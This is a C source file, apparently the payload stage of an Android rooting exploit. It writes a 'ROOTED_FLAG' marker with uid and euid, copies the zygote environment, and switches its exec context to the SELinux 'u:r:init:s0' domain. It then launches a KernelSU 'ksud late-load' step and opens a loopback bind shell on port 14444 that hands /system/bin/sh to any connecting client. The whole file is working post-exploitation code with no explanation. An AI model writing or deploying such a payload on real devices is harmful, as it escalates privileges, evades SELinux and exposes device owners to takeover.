#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

static const char *g_marker = "/data/local/tmp/ROOTED_FLAG";
static const char *g_ksud = NULL;
static const char *g_kmi = NULL;

static void append_marker(const char *text)
{
    int fd = open(g_marker, O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (fd >= 0) {
        ssize_t n = write(fd, text, strlen(text));
        (void)n;
        close(fd);
        chmod(g_marker, 0666);
    }
}

static void write_marker(void)
{
    int fd = open(g_marker, O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0) {
        char b[512];
        int n = snprintf(b, sizeof(b), "uid=%d euid=%d\n", getuid(), geteuid());
        ssize_t w = write(fd, b, (size_t)n);
        (void)w;
        close(fd);
        chmod(g_marker, 0666);
    }
}

static void adopt_zygote_env(void)
{
    FILE *f = popen("pidof zygote64 zygote", "r");
    if (!f)
        return;
    int pid = 0;
    if (fscanf(f, "%d", &pid) != 1)
        pid = 0;
    pclose(f);
    if (!pid)
        return;
    char path[32];
    snprintf(path, sizeof(path), "/proc/%d/environ", pid);
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return;
    static char buf[16384];
    int n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return;
    buf[n] = '\0';
    for (char *p = buf, *end = buf + n; p < end; p += strlen(p) + 1)
        putenv(p);
}

static int run_ksud(void)
{
    adopt_zygote_env();
    setenv("PATH", "/system/bin:/system/xbin:/vendor/bin", 1);
    pid_t pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        char logpath[512];
        snprintf(logpath, sizeof(logpath), "%s.ksud.log", g_marker);
        int fd = open(logpath, O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (fd >= 0) {
            fchmod(fd, 0666);
            dup2(fd, 1);
            dup2(fd, 2);
            close(fd);
        }
        int cf = open("/proc/self/attr/exec", O_WRONLY);
        if (cf >= 0) {
            ssize_t w = write(cf, "u:r:init:s0", 11);
            (void)w;
            close(cf);
        }
        execl(g_ksud, g_ksud, "late-load", "--kmi", g_kmi, NULL);
        dprintf(2, "execl %s failed: %d\n", g_ksud, errno);
        _exit(127);
    }
    int status = 0;
    if (waitpid(pid, &status, 0) < 0) {
        dprintf(2, "waitpid failed: %d\n", errno);
        return -1;
    }
    if (WIFEXITED(status) && WEXITSTATUS(status) == 0)
        return 0;
    if (WIFEXITED(status))
        return WEXITSTATUS(status);
    if (WIFSIGNALED(status))
        return 128 + WTERMSIG(status);
    return -1;
}


int main(int argc, char **argv)
{
    signal(SIGCHLD, SIG_DFL);
    if (argc > 2 && argv[2][0])
        g_marker = argv[2];
    if (argc > 3 && argv[3][0])
        g_ksud = argv[3];
    if (argc > 4 && argv[4][0])
        g_kmi = argv[4];
    write_marker();
    int serve = (argc > 1 && !strcmp(argv[1], "--serve"));
    if (!serve) {
        char b[64];
        snprintf(b, sizeof(b), "payload pid=%d\n", getpid());
        append_marker(b);
    }
    if (g_ksud && g_kmi) {
        append_marker("ksu=starting\n");
        int rc = run_ksud();
        char result[64];
        snprintf(result, sizeof(result), "ksu=%s rc=%d\n", rc == 0 ? "ok" : "fail", rc);
        append_marker(result);
    }
    int l = socket(AF_INET, SOCK_STREAM, 0);
    int one = 1;
    setsockopt(l, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in a = {
        .sin_family = AF_INET,
        .sin_addr.s_addr = htonl(INADDR_LOOPBACK),
        .sin_port = htons(14444),
    };
    if (bind(l, (void *)&a, sizeof(a)) == 0 && listen(l, 8) == 0) {
        char b[64];
        snprintf(b, sizeof(b), "listen=ok pid=%d\n", getpid());
        append_marker(b);
        for (;;) {
            int c = accept(l, NULL, NULL);
            if (c < 0) {
                if (errno == EINTR)
                    continue;
                break;
            }
            pid_t p = fork();
            if (p == 0) {
                dup2(c, 0);
                dup2(c, 1);
                dup2(c, 2);
                close(c);
                execl("/system/bin/sh", "sh", NULL);
                _exit(127);
            }
            close(c);
        }
    }
    char err[64];
    snprintf(err, sizeof(err), "listen=fail errno=%d\n", errno);
    append_marker(err);
    sleep(3600);
    return 0;
}
